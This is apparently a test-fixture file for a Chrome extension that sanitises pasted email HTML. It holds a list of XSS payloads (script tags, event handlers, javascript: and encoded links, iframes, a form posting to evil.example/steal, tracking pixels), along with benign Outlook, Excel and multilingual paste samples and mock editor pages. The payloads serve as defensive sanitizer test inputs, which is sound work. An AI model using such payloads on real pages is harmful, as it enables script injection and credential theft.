// Test material for the Chrome extension. All made up: no real emails or people.

// Hostile HTML someone might copy from a web page or a phishing email. After
// cleaning, none of the dangerous parts may survive, and the words must.
export const HOSTILE = [
    { name: 'script tags', html: '<p>Hello Ravi</p><script>alert(1)</script><p>Meeting at 10:30</p><script src="https://evil.example/x.js"></script>',
        keep: ['Hello Ravi', 'Meeting at 10:30'] },
    { name: 'event handlers', html: '<div><p onclick="steal()">Click text</p><img src="https://cdn.example/chart.png" onerror="steal()" width="300" height="200" alt="chart"><div onmouseover="steal()">Budget 4,500</div><b onfocus="x()" tabindex="0">Bold bit</b></div>',
        keep: ['Click text', 'Budget 4,500', 'Bold bit'] },
    { name: 'javascript: and data: links', html: '<p><a href="javascript:alert(document.cookie)">Open report</a> and <a href=" JaVaScRiPt:alert(1)">second link</a> and <a href="data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;">data link</a> and <a href="vbscript:msgbox">old link</a></p><p><a href="https://example.com/ok">Fine link</a></p>',
        keep: ['Open report', 'second link', 'data link', 'old link', 'Fine link'] },
    { name: 'Markdown link to javascript: in plain text', html: '', plain: 'Visit [the portal](javascript:steal()) today.\n\nThen [this one](https://example.com).',
        keep: ['the portal', 'today', 'this one'] },
    { name: 'iframes', html: '<p>Before frame</p><iframe src="https://evil.example/frame"></iframe><iframe srcdoc="<script>alert(1)</script>"></iframe><p>After frame</p>',
        keep: ['Before frame', 'After frame'] },
    { name: 'forms', html: '<p>Please confirm your account</p><form action="https://evil.example/steal" method="post"><input name="pw" value="secret"><textarea>typed</textarea><select><option>One</option></select><button formaction="https://evil.example/2">Submit now</button></form><p>Form text kept</p>',
        keep: ['Please confirm your account', 'Form text kept'] },
    { name: 'remote tracking images', html: '<table width="600" role="presentation"><tr><td><p>Your order 4471 has shipped.</p><img src="https://track.example/open?id=1" width="1" height="1" alt=""><img src="https://t.example/pixel.gif" style="width:1px;height:1px" alt=""><img src="https://t.example/o.gif" width="0" height="0" style="display:none"><p>Unsubscribe</p></td></tr></table>',
        keep: ['Your order 4471 has shipped.'] },
    { name: 'Outlook conditional comments and CSS that loads things', html: '<div xmlns:o="urn:schemas-microsoft-com:office:office"><p class=MsoNormal style="background:url(https://track.example/bg.gif)">Quarterly growth 12%<o:p></o:p></p><!--[if mso]><img src="https://track.example/mso.gif"><![endif]--><p class=MsoNormal style="behavior:url(x.htc)">Second line<o:p></o:p></p></div>',
        keep: ['Quarterly growth 12%', 'Second line'] },
    { name: 'SVG, objects and page-changing tags', html: '<svg onload="alert(1)"><a href="javascript:alert(2)"><text>svg text</text></a></svg><p>Safe line</p><object data="https://evil.example/x.swf"></object><embed src="https://evil.example/y"><meta http-equiv="refresh" content="0;url=https://evil.example"><base href="https://evil.example/"><link rel="stylesheet" href="https://evil.example/s.css"><p>Last line</p>',
        keep: ['Safe line', 'Last line'] },
    { name: 'mixed-case and encoded tricks', html: '<p><A HREF="jav&#x09;ascript:alert(1)">Tab trick</A> <a href="&#106;avascript:alert(1)">Entity trick</a> <IMG SRC="https://cdn.example/a.png" ONERROR="x()" WIDTH="80" HEIGHT="40"></p><p style="width:expression(alert(1))">Old IE trick</p>',
        keep: ['Tab trick', 'Entity trick', 'Old IE trick'] },
];

// Copied material for the paste tests in the pretend Gmail and Outlook pages.
// Each says what must appear, in order, after pasting.
const mso = b => `<html xmlns:o="urn:schemas-microsoft-com:office:office"><body><div class=WordSection1>${b}</div></body></html>`;
const P = t => `<p class=MsoNormal>${t}<o:p></o:p></p>`;
export const COPIED = [
    { name: 'Outlook email with a list', html: mso(P('Hi team,') + `<p class=MsoListParagraph style='text-indent:-18.0pt;mso-list:l0 level1 lfo1'><span style='mso-list:Ignore'>·<span style='font:7.0pt "Times New Roman"'>&nbsp;&nbsp; </span></span>Venue booked for 14 March<o:p></o:p></p><p class=MsoListParagraph style='text-indent:-18.0pt;mso-list:l0 level1 lfo1'><span style='mso-list:Ignore'>·<span style='font:7.0pt "Times New Roman"'>&nbsp;&nbsp; </span></span>Catering for 45 people<o:p></o:p></p>` + P('Thanks,') + P('Lata')),
        plain: 'Hi team,\n\n·   Venue booked for 14 March\n·   Catering for 45 people\n\nThanks,\n\nLata', words: ['Hi team,', 'Venue booked for 14 March', 'Catering for 45 people', 'Thanks,', 'Lata'], list: 2 },
    { name: 'Excel table', html: '<html xmlns:x="urn:schemas-microsoft-com:office:excel"><body><table><tr><td>Region</td><td>Q1</td><td>Q2</td></tr><tr><td>South</td><td>1,200</td><td>1,450</td></tr><tr><td>North</td><td>900</td><td>1,010</td></tr></table></body></html>',
        plain: 'Region\tQ1\tQ2\nSouth\t1,200\t1,450\nNorth\t900\t1,010', words: ['Region', 'Q1', 'Q2', 'South', '1,200', '1,450', 'North', '900', '1,010'], cells: 9 },
    { name: 'Web page link', html: '<div><p>The form is at <a href="https://example.com/form">this page</a> until <b>Friday</b>.</p><p>Bring two photos.</p></div>',
        plain: 'The form is at this page until Friday.\n\nBring two photos.', words: ['The form is at', 'this page', 'until Friday.', 'Bring two photos.'], link: 'https://example.com/form' },
    { name: 'Hindi, Malayalam, Tamil and emoji', html: '<div dir="ltr"><p>नमस्ते, बैठक कल सुबह १० बजे है।</p><p>ഇന്ന് യോഗം ഉണ്ട്.</p><p>நன்றி 🙏🏽 👨‍👩‍👧</p></div>',
        plain: 'नमस्ते, बैठक कल सुबह १० बजे है।\n\nഇന്ന് യോഗം ഉണ്ട്.\n\nநன்றி 🙏🏽 👨‍👩‍👧', words: ['नमस्ते, बैठक कल सुबह १० बजे है।', 'ഇന്ന് യോഗം ഉണ്ട്.', 'நன்றி 🙏🏽 👨‍👩‍👧'] },
    { name: 'Word document with a heading and bold', html: mso(`<h1 class=MsoHeading1>Project update<o:p></o:p></h1>` + P('The budget is <b>₹4,50,000</b> for Q3.')),
        plain: 'Project update\n\nThe budget is ₹4,50,000 for Q3.', words: ['Project update', 'The budget is', '₹4,50,000', 'for Q3.'] },
];

// Pretend email editors for the extension tests and tools/extension/shortcut-check.mjs
// Gmail's compose box is a plain editable div that lets the browser handle a
// paste; a reply carries the earlier message in a gmail_quote block below.
export const GMAIL = `<!doctype html><meta charset=utf-8><title>Compose</title>
<div class="Am aiL Al editable LW-avf" id="editor" contenteditable="true" role="textbox" aria-label="Message Body" tabindex="1"><div>Hi Asha,</div><div><br></div><div>Thanks for the update on the hall booking.</div><br><div class="gmail_quote"><div dir="ltr" class="gmail_attr">On Mon, 21 Dec 2026 at 10:02, Asha Test &lt;asha@example.com&gt; wrote:<br></div><blockquote class="gmail_quote" style="margin:0px 0px 0px 0.8ex;border-left:1px solid rgb(204,204,204);padding-left:1ex"><div>The hall is booked for 14 March.</div></blockquote></div></div>
<input id="subject" placeholder="Subject"><button id="send">Send</button>`;

// Outlook on the web's editor (Rooster) handles every paste itself: it stops
// the browser, inserts the HTML through its own code, and keeps its own undo
// history, which Ctrl+Z goes back through.
export const OUTLOOK = `<!doctype html><meta charset=utf-8><title>Outlook</title>
<div id="editor" contenteditable="true" role="textbox" aria-label="Message body" class="elementToProof"><div class="elementToProof" style="font-family:Aptos,sans-serif;font-size:12pt">Hello Ravi,</div><div class="elementToProof" style="font-family:Aptos,sans-serif;font-size:12pt">Here are the numbers you asked for.</div><div id="appendonsend"></div><hr><div id="divRplyFwdMsg"><b>From:</b> Ravi Test<br><b>Sent:</b> Monday, 21 December 2026 09:00</div><div>Can you send the numbers?</div></div>
<script>
const editor = document.getElementById('editor');
const undoStack = [];
editor.addEventListener('paste', e => {
    e.preventDefault();
    const html = e.clipboardData.getData('text/html');
    const text = e.clipboardData.getData('text/plain');
    undoStack.push(editor.innerHTML);
    const range = getSelection().getRangeAt(0);
    range.deleteContents();
    const t = document.createElement('template');
    if (html) t.innerHTML = html; else t.content.append(text);
    // Rooster tidies a paste a little; this stands in for that
    t.content.querySelectorAll('[style]').forEach(el => el.style.removeProperty('line-height'));
    const last = t.content.lastChild;
    range.insertNode(t.content);
    if (last) { range.setStartAfter(last); range.collapse(true); getSelection().removeAllRanges(); getSelection().addRange(range); }
    window.pastes = (window.pastes || 0) + 1;
});
editor.addEventListener('keydown', e => {
    if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 'z' && undoStack.length) { e.preventDefault(); editor.innerHTML = undoStack.pop(); }
});
</script>`;

// A page to copy from: whatever the test sets goes on the clipboard on Ctrl+C,
// just as an email client puts it there, scripts and all
export const SOURCE = `<!doctype html><meta charset=utf-8><textarea id="box"></textarea><div id="html" contenteditable></div>
<script>
document.addEventListener('copy', e => { e.preventDefault(); e.clipboardData.setData('text/html', window.H || ''); e.clipboardData.setData('text/plain', window.T || ''); });
document.getElementById('html').addEventListener('paste', e => { e.preventDefault(); window.pasted = { html: e.clipboardData.getData('text/html'), plain: e.clipboardData.getData('text/plain') }; });
</script>`;

